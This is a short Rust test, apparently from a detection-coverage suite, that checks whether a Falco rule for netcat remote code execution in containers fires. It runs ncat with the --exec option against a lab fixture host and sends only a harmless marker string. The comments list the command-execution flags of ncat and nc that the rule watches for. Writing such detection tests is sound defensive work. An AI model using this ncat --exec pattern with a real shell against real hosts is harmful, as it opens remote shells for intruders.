//! TTP composite: netcat_exec
//!
//! Rule under test
//!   Name:     Netcat Remote Code Execution in Container
//!   Ruleset:  Falco rules, commit e822409d (falco_rules.yaml)
//!   Fires on: Execution of ncat inside a container with a command-execution
//!             argument (--exec, --sh-exec, --exec, -e, -c or --lua-exec), or
//!             nc with -e or -c.
//!
//! Behavior
//!   1. Execute /usr/bin/ncat --exec "/usr/bin/printf NETCAT_OK" 198.18.0.1
//!      4444.
//!
//! Remarks
//!   Relies on a fixture peer at 198.18.0.1:4444 that records the received
//!   NETCAT_OK marker to /tmp/lab/received.

fn main() {
if !coverage_suite::begin("netcat_exec") {return;}
let mut cmd = std::process::Command::new("/usr/bin/ncat");
cmd.args(["--exec", "/usr/bin/printf NETCAT_OK", "198.18.0.1", "4444"]);
let out=cmd.output().unwrap(); assert!(out.status.success(), "{:?}", out);
assert_eq!(out.stdout, "".as_bytes());
assert_eq!(std::fs::read("/tmp/lab/received").unwrap(), "NETCAT_OK".as_bytes());
println!("CASE_OK netcat_exec");
}
